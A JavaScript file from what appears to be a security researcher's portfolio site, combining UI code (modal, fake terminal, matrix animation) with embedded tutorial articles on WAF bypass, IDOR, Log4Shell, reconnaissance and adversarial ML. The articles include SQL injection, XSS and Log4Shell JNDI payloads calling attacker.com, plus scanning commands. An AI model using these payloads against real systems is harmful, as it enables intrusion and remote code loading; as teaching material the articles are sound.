// ========================
// Global Variables
// ========================
let playerXP = 0;
let playerLevel = 1;
let unlockedBadges = 0;
let soundEnabled = false;

// Track which challenge IDs have been unlocked (persisted to localStorage)
const BADGE_ICONS = ['fa-bug', 'fa-code', 'fa-lock-open', 'fa-brain', 'fa-trophy', 'fa-crown'];

// ========================
// HTML Escaping Helper (prevents XSS)
// ========================
function escHtml(str) {
    return String(str)
        .replace(/&/g, '&amp;')
        .replace(/</g, '&lt;')
        .replace(/>/g, '&gt;')
        .replace(/"/g, '&quot;')
        .replace(/'/g, '&#39;');
}

// ========================
// Article Content Database
// ========================
const articlesData = {
    'waf-bypass': {
        title: 'Bypassing Modern WAFs: A Practical Guide',
        category: 'Security',
        date: 'January 2025',
        readTime: '12 min read',
        image: 'fa-shield-alt',
        content: [
            { type: 'h2', text: 'Introduction' },
            { type: 'p', text: 'Web Application Firewalls (WAFs) are the first line of defense for modern web applications. However, they are not infallible. In this comprehensive guide, we will explore advanced techniques to circumvent WAF protections.' },
            { type: 'h3', text: 'Understanding WAF Architecture' },
            { type: 'p', text: 'Modern WAFs use multiple detection layers:' },
            { type: 'ul', items: ['Signature-based detection: Matches known attack patterns', 'Behavioral analysis: Monitors request patterns', 'Rate limiting: Blocks excessive requests', 'Machine learning: Identifies anomalous behavior'] },
            { type: 'h3', text: 'Technique 1: Protocol Level Obfuscation' },
            { type: 'code', text: 'GET /search?q=admin&q=\' OR 1=1--\n\nDouble URL Encoding:\nGET /search?q=%2527%2521%253D%2527', lang: 'http' },
            { type: 'h3', text: 'Technique 2: Payload Transformation' },
            { type: 'code', text: 'Unicode/HTML Encoding:\n&lt;script&gt;alert(1)&lt;/script&gt;\n\nMixed case injection:\n&lt;ScrIpT&gt;alert(1)&lt;/sCrIpT&gt;', lang: 'html' },
            { type: 'h3', text: 'Technique 3: Timing-Based Attacks' },
            { type: 'p', text: 'Using SLEEP() and BENCHMARK() functions to infer WAF behavior:' },
            { type: 'code', text: 'MySQL blind injection timing:\n\' AND (SELECT COUNT(*) FROM users WHERE username=\'admin\' AND SLEEP(5))>0--\n\nPostgreSQL:\n\'; SELECT pg_sleep(10);--', lang: 'sql' },
            { type: 'h3', text: 'Defense Recommendations' },
            { type: 'ol', items: ['Implement defense-in-depth strategy', 'Regular WAF rule updates and tuning', 'Use positive security model (allowlist)', 'Deploy additional layers of protection', 'Conduct regular penetration testing'] },
            { type: 'h3', text: 'Conclusion' },
            { type: 'p', text: 'WAF bypass techniques evolve constantly. Security teams must stay updated with latest attack vectors and implement comprehensive security strategies beyond WAF reliance.' },
            { type: 'tags', items: ['WAF', 'Web Security', 'Penetration Testing'] }
        ]
    },
    'idor': {
        title: 'How I Earned $10K from IDOR Vulnerabilities',
        category: 'Bug Bounty',
        date: 'December 2024',
        readTime: '15 min read',
        image: 'fa-money-bill-wave',
        content: [
            { type: 'h2', text: 'The $10K IDOR Journey' },
            { type: 'p', text: 'Insecure Direct Object Reference (IDOR) vulnerabilities remain one of the most profitable bug bounty findings. Here is how I found and exploited these vulnerabilities to earn $10,000 in a single program.' },
            { type: 'h3', text: 'What is IDOR?' },
            { type: 'p', text: 'IDOR occurs when an application exposes direct references to internal objects (database keys, file names, etc.) without proper authorization checks.' },
            { type: 'h3', text: 'Finding IDOR Vulnerabilities' },
            { type: 'h4', text: '1. Parameter-Based IDOR' },
            { type: 'code', text: 'Normal request:\nGET /api/user/profile/12345\n\nManipulating the ID:\nGET /api/user/profile/12346', lang: 'http' },
            { type: 'h4', text: '2. HTTP Method Switching' },
            { type: 'code', text: 'GET request returns data:\nGET /api/settings\n\nChanging to PUT/DELETE:\nPUT /api/settings\n{"email_notifications": false}', lang: 'http' },
            { type: 'h4', text: '3. UUID Enumeration' },
            { type: 'code', text: 'Sequential IDs:\nGET /api/invoices/1234\n\nUUIDs - harder to enumerate:\nGET /api/invoices/550e8400-e29b-41d4-a716-446655440000', lang: 'http' },
            { type: 'h3', text: 'The $10K Findings' },
            { type: 'h4', text: 'Finding #1: Account Takeover via Email Change' },
            { type: 'p', text: 'A critical IDOR allowed me to change any user email address without authentication:' },
            { type: 'code', text: 'POST /api/user/settings/email\n{\n  "new_email": "attacker@evil.com"\n}', lang: 'json' },
            { type: 'h4', text: 'Finding #2: Payment Information Disclosure' },
            { type: 'p', text: 'API endpoint exposed all payment records for any user:' },
            { type: 'code', text: 'GET /api/payments?user_id=12345', lang: 'http' },
            { type: 'h3', text: 'Tips for Finding IDOR' },
            { type: 'ul', items: ['Always test with multiple user accounts', 'Look for sequential IDs and try to enumerate', 'Test all HTTP methods (GET, POST, PUT, DELETE)', 'Check for direct object references in URLs and API parameters', 'Analyze JavaScript files for API endpoints'] },
            { type: 'h3', text: 'Conclusion' },
            { type: 'p', text: 'IDOR vulnerabilities are everywhere if you know where to look. The key is thorough testing and understanding the application object references and authorization mechanisms.' },
            { type: 'tags', items: ['IDOR', 'Bug Bounty', 'API Security'] }
        ]
    },
    'adversarial': {
        title: 'Adversarial Attacks on Neural Networks',
        category: 'AI/ML',
        date: 'November 2024',
        readTime: '18 min read',
        image: 'fa-brain',
        content: [
            { type: 'h2', text: 'Understanding Adversarial Attacks' },
            { type: 'p', text: 'Adversarial machine learning is a fascinating field where attackers exploit vulnerabilities in neural networks by crafting malicious inputs that cause models to misbehave.' },
            { type: 'h3', text: 'What Are Adversarial Examples?' },
            { type: 'p', text: 'Adversarial examples are inputs to machine learning models that an attacker has purposely designed to cause the model to make a mistake. They are like optical illusions for AI.' },
            { type: 'h3', text: 'Types of Attacks' },
            { type: 'h4', text: '1. Fast Gradient Sign Method (FGSM)' },
            { type: 'code', text: 'import tensorflow as tf\n\ndef fgsm_attack(image, epsilon, gradient):\n    sign = tf.sign(gradient)\n    perturbed = image + epsilon * sign\n    return perturbed', lang: 'python' },
            { type: 'h4', text: '2. Projected Gradient Descent (PGD)' },
            { type: 'p', text: 'PGD is an iterative attack that is more powerful than FGSM:' },
            { type: 'code', text: 'def pgd_attack(model, image, epsilon, alpha, iterations):\n    original = image\n    for i in range(iterations):\n        with tf.GradientTape() as tape:\n            tape.watch(image)\n            prediction = model(image)\n            loss = tf.keras.losses.sparse_categorical_crossentropy(target, prediction)\n        gradient = tape.gradient(loss, image)\n        image = image + alpha * tf.sign(gradient)\n        image = tf.clip_by_value(image, original - epsilon, original + epsilon)\n    return image', lang: 'python' },
            { type: 'h3', text: 'Real-World Implications' },
            { type: 'ul', items: ['Autonomous Vehicles: Stop signs misclassified as speed limits', 'Medical Imaging: Cancerous tumors classified as benign', 'Facial Recognition: Biometric systems bypassed', 'Spam Detection: Malicious emails bypass filters'] },
            { type: 'h3', text: 'Defense Mechanisms' },
            { type: 'h4', text: 'Adversarial Training' },
            { type: 'code', text: 'def adversarial_training(model, x_train, y_train):\n    for epoch in range(epochs):\n        for batch in range(len(x_train)):\n            x, y = x_train[batch], y_train[batch]\n            adv_x = fgsm_attack(model, x, y, epsilon=0.3)\n            model.train_on_batch(adv_x, y)', lang: 'python' },
            { type: 'h4', text: 'Input Preprocessing' },
            { type: 'ul', items: ['Feature squeezing (reducing color depth)', 'Input transformation (random resizing, padding)', 'JPEG compression'] },
            { type: 'h3', text: 'Conclusion' },
            { type: 'p', text: 'As AI systems become more prevalent, understanding and defending against adversarial attacks is crucial. This is an active area of research with many open questions.' },
            { type: 'tags', items: ['AI Security', 'Neural Networks', 'Adversarial ML'] }
        ]
    },
    'zeroday': {
        title: 'Zero-Day Exploitation in Real-World Scenarios',
        category: 'Security',
        date: 'October 2024',
        readTime: '20 min read',
        image: 'fa-lock',
        content: [
            { type: 'h2', text: 'Zero-Day Vulnerabilities: Real Cases' },
            { type: 'p', text: 'Zero-day vulnerabilities are among the most dangerous security flaws because they are unknown to the vendor and have no patch. Let us examine real-world cases.' },
            { type: 'h3', text: 'Famous Zero-Day Cases' },
            { type: 'h4', text: '1. Stuxnet (2010)' },
            { type: 'p', text: 'One of the most sophisticated malware ever discovered, targeting Iranian nuclear centrifuges:' },
            { type: 'ul', items: ['Exploited 4 zero-day vulnerabilities', 'Used rootkit technology', 'Targeted PLCs (Programmable Logic Controllers)', 'Estimated damage: 1,000+ centrifuges destroyed'] },
            { type: 'h4', text: '2. EternalBlue (2017)' },
            { type: 'p', text: 'SMB vulnerability exploited by WannaCry and NotPetya:' },
            { type: 'ul', items: ['Affected: Windows XP to Windows 10', 'Impact: Global ransomware attacks', 'Estimated damage: $10 billion+'] },
            { type: 'h4', text: '3. Log4Shell (2021)' },
            { type: 'p', text: 'Critical vulnerability in Apache Log4j:' },
            { type: 'code', text: 'JNDI lookup injection:\n${jndi:ldap://attacker.com/a}\n\nPayload examples:\n${${lower:j}ndi:${lower:l}dap://attacker.com/a}\n${${::-j}${::-n}${::-d}${::-i}:${::-l}${::-d}${::-a}${::-p}://attacker.com/a}', lang: 'java' },
            { type: 'h3', text: 'Anatomy of a Zero-Day Attack' },
            { type: 'h4', text: 'Discovery Phase' },
            { type: 'ul', items: ['Fuzzing - automated testing', 'Code review - manual analysis', 'Reverse engineering - binary analysis', 'Threat intelligence - monitoring dark web'] },
            { type: 'h4', text: 'Exploitation Phase' },
            { type: 'code', text: '#include <stdio.h>\n#include <string.h>\n\nvoid vulnerable_function(char *str) {\n    char buffer[256];\n    strcpy(buffer, str);\n}\n\nint main(int argc, char *argv[]) {\n    vulnerable_function(argv[1]);\n    return 0;\n}', lang: 'c' },
            { type: 'h3', text: 'Protection Strategies' },
            { type: 'ol', items: ['Defense-in-depth architecture', 'Regular security assessments', 'Network segmentation', 'Intrusion detection systems', 'Threat hunting teams', 'Patching management'] },
            { type: 'h3', text: 'Conclusion' },
            { type: 'p', text: 'Zero-day exploits represent the peak of cyber threats. Organizations must assume breach mentality and implement robust detection capabilities.' },
            { type: 'tags', items: ['Zero-Day', 'Exploitation', 'Vulnerability Research'] }
        ]
    },
    'recon': {
        title: 'Mastering Reconnaissance for Bug Bounty',
        category: 'Bug Bounty',
        date: 'September 2024',
        readTime: '22 min read',
        image: 'fa-search',
        content: [
            { type: 'h2', text: 'The Art of Reconnaissance' },
            { type: 'p', text: 'Reconnaissance is the most critical phase in bug bounty hunting. The more information you gather, the more attack surface you can explore. Here is my comprehensive guide.' },
            { type: 'h3', text: 'Passive Reconnaissance' },
            { type: 'h4', text: '1. WHOIS Lookup' },
            { type: 'code', text: 'whois target.com\n\nKey information to extract:\n- Registrar\n- Registration date\n- Nameservers\n- Admin contact (for social engineering)', lang: 'bash' },
            { type: 'h4', text: '2. Certificate Transparency Logs' },
            { type: 'code', text: 'Using crt.sh:\ncurl "https://crt.sh/?q=target.com&output=json" | jq .\n\nUsing certspotter:\ncurl "https://api.certspotter.com/v1/issuances?domain=target.com"', lang: 'bash' },
            { type: 'h4', text: '3. DNS Enumeration' },
            { type: 'code', text: 'Subdomain enumeration with amass:\namass enum -passive -d target.com\n\nUsing assetfinder:\nassetfinder --subs-only target.com\n\nDNS aggregation:\npython3 dnsenum.py target.com', lang: 'bash' },
            { type: 'h3', text: 'Active Reconnaissance' },
            { type: 'h4', text: 'Port Scanning' },
            { type: 'code', text: 'Quick scan:\nnmap -sV --script vuln target.com\n\nFull port scan:\nnmap -p- target.com\n\nUDP scan:\nnmap -sU target.com', lang: 'bash' },
            { type: 'h4', text: 'Web Crawling' },
            { type: 'code', text: 'Using ffuf for directory discovery:\nffuf -u http://target.com/FUZZ -w wordlist.txt\n\nUsing gospider:\ngospider -s target.com -q', lang: 'bash' },
            { type: 'h3', text: 'Automation Tools' },
            { type: 'h4', text: 'ReconFTW' },
            { type: 'code', text: 'All-in-one reconnaissance:\n./reconftw.sh -d target.com -a', lang: 'bash' },
            { type: 'h4', text: 'Assetnote' },
            { type: 'code', text: 'Continuous monitoring:\nassetnote quick-scan target.com', lang: 'bash' },
            { type: 'h3', text: 'Key Areas to Explore' },
            { type: 'ul', items: ['Subdomains: *.target.com, dev.*, staging.*', 'Parameters: ?id=, ?q=, ?search=', 'Endpoints: /api/, /admin/, /v1/', 'Technology: CMS, frameworks, libraries', 'Third-party integrations: AWS, S3, GitHub'] },
            { type: 'h3', text: 'Documentation' },
            { type: 'p', text: 'Always document your findings:' },
            { type: 'code', text: '- Target: target.com\n- Discovered Subdomains: []\n- Open Ports: []\n- Technology Stack: []\n- Potential Vulnerabilities: []', lang: 'yaml' },
            { type: 'h3', text: 'Conclusion' },
            { type: 'p', text: 'Quality reconnaissance separates successful bug hunters from the rest. Invest time in gathering comprehensive information about your targets.' },
            { type: 'tags', items: ['Reconnaissance', 'Bug Bounty', 'Enumeration'] }
        ]
    },
    'llm-security': {
        title: 'Building LLM-Powered Security Tools',
        category: 'AI/ML',
        date: 'August 2024',
        readTime: '25 min read',
        image: 'fa-network-wired',
        content: [
            { type: 'h2', text: 'AI-Powered Security Solutions' },
            { type: 'p', text: 'Large Language Models are revolutionizing cybersecurity. In this guide, I will show you how to build powerful AI-driven security tools.' },
            { type: 'h3', text: 'Architecture Overview' },
            { type: 'code', text: '+-------------+    +------------+    +-------------+\n| User Input  | -> | LLM Engine | -> | Security    |\n| (Prompt)    |    | (GPT-4)     |    | Analysis    |\n+-------------+    +------------+    +-------------+\n                           |\n                           v\n                    +-------------+\n                    | Knowledge   |\n                    | Base        |\n                    +-------------+', lang: 'text' },
            { type: 'h3', text: 'Building a Vulnerability Analyzer' },
            { type: 'h4', text: 'Step 1: Setting Up the Environment' },
            { type: 'code', text: 'Install required packages:\npip install openai langchain python-dotenv\n\nexport OPENAI_API_KEY="your-api-key"', lang: 'bash' },
            { type: 'h4', text: 'Step 2: Creating the Analyzer' },
            { type: 'code', text: 'from langchain import LLMChain, PromptTemplate\nfrom langchain.llms import OpenAI\n\nllm = OpenAI(temperature=0.7, model="gpt-4")\n\ntemplate = """\nYou are a cybersecurity expert. Analyze the following code for vulnerabilities:\n```{code}\n{code}\n```\n\nProvide:\n1. Vulnerability type\n2. Severity (Critical/High/Medium/Low)\n3. Exploitation method\n4. Remediation suggestions\n"""', lang: 'python' },
            { type: 'h3', text: 'Automated Penetration Testing Assistant' },
            { type: 'h4', text: 'Building RAG-Powered Tool' },
            { type: 'code', text: 'from langchain.vectorstores import Chroma\nfrom langchain.embeddings import OpenAIEmbeddings\n\ndocs = [\n    "SQL injection occurs when user input is not properly sanitized...",\n    "XSS vulnerabilities allow injection of malicious scripts...",\n]\n\nembeddings = OpenAIEmbeddings()\nvectorstore = Chroma.from_texts(docs, embeddings)\n\ndef query_security_assistant(question):\n    docs = vectorstore.similarity_search(question)\n    context = "\\n".join([d.page_content for d in docs])\n    response = llm(f"Context: {context}\\nQuestion: {question}")\n    return response', lang: 'python' },
            { type: 'h3', text: 'Real-World Applications' },
            { type: 'h4', text: '1. Code Review Assistant' },
            { type: 'ul', items: ['Automated PR reviews', 'Security best practices checking', 'Secret detection'] },
            { type: 'h4', text: '2. Log Analysis' },
            { type: 'ul', items: ['Anomaly detection in logs', 'Incident correlation', 'Threat pattern matching'] },
            { type: 'h4', text: '3. Phishing Detection' },
            { type: 'ul', items: ['Email content analysis', 'URL classification', 'Sender reputation scoring'] },
            { type: 'h3', text: 'Important Considerations' },
            { type: 'h4', text: 'Security Concerns' },
            { type: 'ul', items: ['Prompt Injection: Users may try to manipulate the AI', 'Data Privacy: Sensitive data in prompts', 'Hallucinations: AI may provide incorrect security advice'] },
            { type: 'h4', text: 'Best Practices' },
            { type: 'ol', items: ['Implement output validation', 'Use sandboxed environments', 'Log all interactions', 'Keep human oversight'] },
            { type: 'h3', text: 'Conclusion' },
            { type: 'p', text: 'LLMs are powerful tools for security professionals. When combined with traditional security tools, they can significantly enhance your capabilities.' },
            { type: 'tags', items: ['LLM', 'AI Security', 'Automation'] }
        ]
    }
};

// ========================
// Helper: Render Article Content (XSS-safe)
// ========================
function renderArticleContent(contentArray) {
    let html = '';
    contentArray.forEach(function(item) {
        switch (item.type) {
            case 'h2':
                html += '<h2>' + escHtml(item.text) + '</h2>';
                break;
            case 'h3':
                html += '<h3>' + escHtml(item.text) + '</h3>';
                break;
            case 'h4':
                html += '<h4>' + escHtml(item.text) + '</h4>';
                break;
            case 'p':
                html += '<p>' + escHtml(item.text) + '</p>';
                break;
            case 'ul':
                html += '<ul>';
                item.items.forEach(function(li) { html += '<li>' + escHtml(li) + '</li>'; });
                html += '</ul>';
                break;
            case 'ol':
                html += '<ol>';
                item.items.forEach(function(li) { html += '<li>' + escHtml(li) + '</li>'; });
                html += '</ol>';
                break;
            case 'code':
                // Code blocks intentionally use pre-escaped content from the data object
                html += '<pre><code class="language-' + escHtml(item.lang) + '">' + item.text + '</code></pre>';
                break;
            case 'tags':
                html += '<div class="article-footer"><div class="tags">';
                item.items.forEach(function(tag) { html += '<span class="tag">' + escHtml(tag) + '</span>'; });
                html += '</div></div>';
                break;
        }
    });
    return html;
}

// ========================
// Article Modal — single canonical implementation
// ========================
function openArticle(articleId) {
    var article = articlesData[articleId];
    if (!article) return;

    var modal = document.getElementById('articleModal');
    var modalBody = document.getElementById('modalBody');
    if (!modal || !modalBody) return;

    var contentHtml = renderArticleContent(article.content);

    modalBody.innerHTML =
        '<div class="article-header">' +
            '<div class="article-meta">' +
                '<span class="article-category">' + escHtml(article.category) + '</span>' +
                '<span class="article-date">' + escHtml(article.date) + '</span>' +
                '<span class="article-read-time">' + escHtml(article.readTime) + '</span>' +
            '</div>' +
            '<h1>' + escHtml(article.title) + '</h1>' +
        '</div>' +
        '<div class="article-body">' + contentHtml + '</div>';

    modal.classList.add('active');
    document.body.style.overflow = 'hidden';

    // Scroll modal body to top on re-open
    modalBody.scrollTop = 0;

    // Trigger enter animation
    setTimeout(function() {
        var mc = modal.querySelector('.modal-content');
        if (mc) mc.classList.add('animate-in');
    }, 50);
}

function closeArticle() {
    var modal = document.getElementById('articleModal');
    if (!modal) return;
    var mc = modal.querySelector('.modal-content');
    if (mc) mc.classList.remove('animate-in');
    modal.classList.remove('active');
    document.body.style.overflow = '';
}

// ========================
// Document Ready — single entry point
// ========================
document.addEventListener('DOMContentLoaded', function() {
    // Inject notification keyframe styles
    injectNotificationStyles();

    // Apply saved theme BEFORE any rendering to avoid flash
    applySavedTheme();

    initLoader();

    // Only init custom cursor on non-touch devices (fix: cursor loop on mobile)
    if (!('ontouchstart' in window) && !navigator.maxTouchPoints) {
        initCursor();
    }

    initMatrix();
    initTheme();
    initNavigation();
    initScrollEffects();
    initSkillBars();
    initProjectFilters();
    initTerminal();
    initContactForm();
    initAchievements();
    initKeyboard();
    initTyping();
    initStatCounters();
    initSoundToggle();
    initSmoothScroll();

    // Defer Three.js until after loader hides to avoid resource contention
    setTimeout(function() {
        initThreeJS();
    }, 2600);

    // Modal: close on overlay click (single listener, correct target check)
    var modal = document.getElementById('articleModal');
    if (modal) {
        modal.addEventListener('click', function(e) {
            if (e.target === modal || e.target.classList.contains('modal-overlay')) {
                closeArticle();
            }
        });
    }
});

// ========================
// Loader
// ========================
function initLoader() {
    var loader = document.getElementById('loader');
    if (!loader) return;
    // Hide on window load or after 2.5s, whichever comes first
    var hide = function() {
        loader.classList.add('hidden');
    };
    window.addEventListener('load', function() {
        setTimeout(hide, 500);
    });
    // Safety fallback
    setTimeout(hide, 2500);
}

// ========================
// Apply Saved Theme (called before initTheme to prevent FOUC)
// ========================
function applySavedTheme() {
    var savedTheme = localStorage.getItem('theme');
    if (savedTheme === 'light') {
        document.documentElement.setAttribute('data-theme', 'light');
    }
}

// ========================
// Custom Cursor (desktop only)
// ========================
function initCursor() {
    var cursor = document.querySelector('.cursor');
    var follower = document.querySelector('.cursor-follower');
    if (!cursor || !follower) return;

    var mouseX = 0, mouseY = 0;
    var followerX = 0, followerY = 0;
    var rafId = null;

    document.addEventListener('mousemove', function(e) {
        mouseX = e.clientX;
        mouseY = e.clientY;
        cursor.style.left = mouseX + 'px';
        cursor.style.top = mouseY + 'px';
    });

    function animateFollower() {
        followerX += (mouseX - followerX) * 0.1;
        followerY += (mouseY - followerY) * 0.1;
        follower.style.left = followerX + 'px';
        follower.style.top = followerY + 'px';
        rafId = requestAnimationFrame(animateFollower);
    }
    animateFollower();

    // Hover scale effect — re-query on each hover for dynamically added elements
    function attachHoverEffects() {
        document.querySelectorAll('a, button, .project-card, .article-card, .cert-card').forEach(function(el) {
            if (el._cursorBound) return; // avoid double-binding
            el._cursorBound = true;
            el.addEventListener('mouseenter', function() {
                cursor.style.transform = 'scale(1.5)';
                follower.style.transform = 'scale(1.5)';
            });
            el.addEventListener('mouseleave', function() {
                cursor.style.transform = 'scale(1)';
                follower.style.transform = 'scale(1)';
            });
        });
    }
    attachHoverEffects();

    document.body.style.cursor = 'none';
}

// ========================
// Matrix Rain
// ========================
function initMatrix() {
    var canvas = document.getElementById('matrixCanvas');
    if (!canvas) return;

    var ctx = canvas.getContext('2d');
    var matrixChars = 'ABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789@#$%^&*()_+-=[]{}|;:,.<>?アイウエオカキクケコサシスセソタチツテトナニヌネノハヒフヘホマミムメモヤユヨラリルレロワヲン';
    var charArray = matrixChars.split('');
    var fontSize = 14;
    var columns, drops;

    function resize() {
        canvas.width = window.innerWidth;
        canvas.height = window.innerHeight;
        // Recalculate columns and reset drops on resize/orientation change
        columns = Math.floor(canvas.width / fontSize);
        drops = new Array(columns).fill(1);
    }
    resize();

    function drawMatrix() {
        ctx.fillStyle = 'rgba(10, 10, 15, 0.05)';
        ctx.fillRect(0, 0, canvas.width, canvas.height);
        ctx.font = fontSize + 'px monospace';

        for (var i = 0; i < drops.length; i++) {
            var char = charArray[Math.floor(Math.random() * charArray.length)];
            var hue = Math.random();
            if (hue < 0.33) ctx.fillStyle = '#00ffff';
            else if (hue < 0.66) ctx.fillStyle = '#00ff88';
            else ctx.fillStyle = '#ff00ff';

            ctx.fillText(char, i * fontSize, drops[i] * fontSize);

            if (drops[i] * fontSize > canvas.height && Math.random() > 0.975) {
                drops[i] = 0;
            }
            drops[i]++;
        }
    }

    setInterval(drawMatrix, 50);

    // Debounced resize to avoid thrashing on continuous resize events
    var resizeTimer;
    window.addEventListener('resize', function() {
        clearTimeout(resizeTimer);
        resizeTimer = setTimeout(resize, 150);
    });
}

// ========================
// Theme Toggle
// ========================
function initTheme() {
    var toggle = document.getElementById('themeToggle');
    if (!toggle) return;
    var html = document.documentElement;

    // Sync icon to current theme state
    function syncIcon() {
        var icon = toggle.querySelector('i');
        if (!icon) return;
        var isLight = html.getAttribute('data-theme') === 'light';
        icon.className = isLight ? 'fas fa-sun' : 'fas fa-moon';
    }
    syncIcon();

    toggle.addEventListener('click', function() {
        var isLight = html.getAttribute('data-theme') === 'light';
        html.setAttribute('data-theme', isLight ? 'dark' : 'light');
        localStorage.setItem('theme', isLight ? 'dark' : 'light');
        syncIcon();
    });
}

// ========================
// Navigation
// ========================
function initNavigation() {
    var navbar = document.getElementById('navbar');
    var navLinks = document.getElementById('navLinks');
    var hamburger = document.getElementById('hamburger');
    if (!navbar || !navLinks || !hamburger) return;

    hamburger.addEventListener('click', function() {
        navLinks.classList.toggle('active');
        hamburger.classList.toggle('active');
    });

    // Close mobile menu on any nav link click
    navLinks.querySelectorAll('a').forEach(function(link) {
        link.addEventListener('click', function() {
            navLinks.classList.remove('active');
            hamburger.classList.remove('active');
        });
    });

    // Navbar background on scroll
    window.addEventListener('scroll', function() {
        var isLight = document.documentElement.getAttribute('data-theme') === 'light';
        if (window.scrollY > 100) {
            navbar.style.background = isLight
                ? 'rgba(240, 242, 245, 0.98)'
                : 'rgba(10, 10, 15, 0.95)';
        } else {
            navbar.style.background = isLight
                ? 'rgba(240, 242, 245, 0.9)'
                : 'rgba(10, 10, 15, 0.8)';
        }
    }, { passive: true });
}

// ========================
// Scroll Effects
// ========================
function initScrollEffects() {
    var sections = document.querySelectorAll('.section');
    var scrollTop = document.getElementById('scrollTop');

    var fadeObserver = new IntersectionObserver(function(entries) {
        entries.forEach(function(entry) {
            if (entry.isIntersecting) {
                entry.target.classList.add('fade-in');
            }
        });
    }, { threshold: 0.1 });

    sections.forEach(function(section) {
        fadeObserver.observe(section);
    });

    if (scrollTop) {
        scrollTop.addEventListener('click', function() {
            window.scrollTo({ top: 0, behavior: 'smooth' });
        });

        window.addEventListener('scroll', function() {
            var visible = window.scrollY > 500;
            scrollTop.style.opacity = visible ? '1' : '0';
            scrollTop.style.pointerEvents = visible ? 'all' : 'none';
        }, { passive: true });
    }
}

// ========================
// Skill Bars Animation
// ========================
function initSkillBars() {
    var skillBars = document.querySelectorAll('.skill-bar');

    var observer = new IntersectionObserver(function(entries) {
        entries.forEach(function(entry) {
            if (entry.isIntersecting) {
                var percentage = entry.target.getAttribute('data-percentage');
                entry.target.style.setProperty('--percentage', percentage + '%');
                entry.target.classList.add('animate');
                observer.unobserve(entry.target); // animate only once
            }
        });
    }, { threshold: 0.5 });

    skillBars.forEach(function(bar) {
        observer.observe(bar);
    });
}

// ========================
// Project Filters
// ========================
function initProjectFilters() {
    var buttons = document.querySelectorAll('.filter-btn');
    var projects = document.querySelectorAll('.project-card');

    buttons.forEach(function(btn) {
        btn.addEventListener('click', function() {
            var filter = btn.getAttribute('data-filter');

            buttons.forEach(function(b) { b.classList.remove('active'); });
            btn.classList.add('active');

            projects.forEach(function(project) {
                var category = project.getAttribute('data-category');
                var show = filter === 'all' || category === filter;

                if (show) {
                    project.style.display = 'block';
                    // rAF ensures display:block is painted before opacity transition starts
                    requestAnimationFrame(function() {
                        project.style.opacity = '1';
                        project.style.transform = 'translateY(0)';
                    });
                } else {
                    project.style.opacity = '0';
                    project.style.transform = 'translateY(20px)';
                    setTimeout(function() {
                        if (project.style.opacity === '0') {
                            project.style.display = 'none';
                        }
                    }, 300);
                }
            });
        });
    });
}

// ========================
// Terminal
// ========================
function initTerminal() {
    var input = document.getElementById('terminalInput');
    var output = document.getElementById('terminalOutput');
    if (!input || !output) return;

    var commands = {
        help:     function() { return 'Available commands: help, about, skills, projects, contact, matrix, neofetch, clear'; },
        about:    function() { return 'Name: CyberVibe\nRole: AI Developer & Security Researcher\nLocation: Matrix\nPassion: Building intelligent & secure systems\nGitHub: github.com/Devid345/cyber-vibe'; },
        skills:   function() { return 'Programming: Python, JavaScript, Rust, Go\nSecurity: Penetration Testing, Bug Bounty, Network Security\nAI/ML: TensorFlow, PyTorch, LLM Fine-tuning\nTools: Burp Suite, Metasploit, Wireshark'; },
        projects: function() { return '1. NeuralNet Scanner - AI-powered vulnerability scanner\n2. PenTest Toolkit - All-in-one pentest framework\n3. ChatBot Elite - Cybersecurity LLM assistant\n4. SecureAuth Portal - Zero-trust auth system\n5. BugHunter Pro - Automated vulnerability scanner'; },
        contact:  function() { return 'GitHub: github.com/Devid345/cyber-vibe\nLive:   cybervibe.work.gd'; },
        matrix:   function() { return 'TAKING THE RED PILL\nThe Matrix has you...\nFollow the white rabbit.'; },
        neofetch: function() { return 'CyberVibe@Portfolio\n-------------------\nOS: Web 3.0\nKernel: JavaScript ES2024\nShell: CyberShell v1.0\nDE: Glassmorphism\nTheme: Cyberpunk Dark'; },
        clear:    function() { output.innerHTML = ''; return null; }
    };

    function appendLine(text, isCommand) {
        var div = document.createElement('div');
        div.className = 'terminal-line';
        var prompt = document.createElement('span');
        prompt.className = 'terminal-prompt';
        prompt.textContent = '$';
        var content = document.createElement('span');
        // Terminal output is always treated as plain text — no HTML injection
        content.textContent = ' ' + text;
        div.appendChild(prompt);
        div.appendChild(content);
        output.appendChild(div);
    }

    function createOutput(text) {
        if (text === null) return;
        text.split('\n').forEach(function(line) { appendLine(line, false); });
        output.scrollTop = output.scrollHeight;
    }

    input.addEventListener('keydown', function(e) {
        if (e.key === 'Enter') {
            var cmd = input.value.trim().toLowerCase();
            if (!cmd) return;
            appendLine(cmd, true);
            var fn = commands[cmd];
            if (fn) {
                createOutput(fn());
            } else {
                createOutput('Command not found: ' + cmd + '. Type "help" for available commands.');
            }
            input.value = '';
            output.scrollTop = output.scrollHeight;
        }
    });
}

// ========================
// Contact Form (demo mode — clearly labelled)
// ========================
function initContactForm() {
    var form = document.getElementById('contactForm');
    if (!form) return;

    form.addEventListener('submit', function(e) {
        e.preventDefault();
        var btn = form.querySelector('button[type="submit"]');
        if (!btn) return;
        var originalHtml = btn.innerHTML;
        btn.innerHTML = '<span>Sending...</span>';
        btn.disabled = true;

        // NOTE: This is a portfolio demo — no backend is connected.
        // To send real emails, integrate Formspree, EmailJS, or Netlify Forms.
        setTimeout(function() {
            btn.innerHTML = '<span>Demo — not submitted</span><i class="fas fa-info-circle"></i>';
            btn.style.background = 'var(--accent-green)';

            setTimeout(function() {
                btn.innerHTML = originalHtml;
                btn.style.background = '';
                btn.disabled = false;
                form.reset();
            }, 3000);
        }, 1000);
    });
}

// ========================
// Three.js Scene (deferred — called after loader hides)
// ========================
function initThreeJS() {
    var container = document.getElementById('threeScene');
    if (!container || typeof THREE === 'undefined') return;

    var scene = new THREE.Scene();
    var camera = new THREE.PerspectiveCamera(75, window.innerWidth / window.innerHeight, 0.1, 1000);
    camera.position.z = 30;

    var renderer = new THREE.WebGLRenderer({ alpha: true, antialias: true });
    renderer.setSize(window.innerWidth, window.innerHeight);
    renderer.setPixelRatio(Math.min(window.devicePixelRatio, 2)); // cap at 2x for perf
    container.appendChild(renderer.domElement);

    // Particles
    var particleCount = 500;
    var geometry = new THREE.BufferGeometry();
    var positions = new Float32Array(particleCount * 3);
    var colors = new Float32Array(particleCount * 3);
    var colorPalette = [
        new THREE.Color(0x00ffff),
        new THREE.Color(0xff00ff),
        new THREE.Color(0x00ff88),
        new THREE.Color(0xff8800)
    ];

    for (var i = 0; i < particleCount; i++) {
        positions[i * 3]     = (Math.random() - 0.5) * 60;
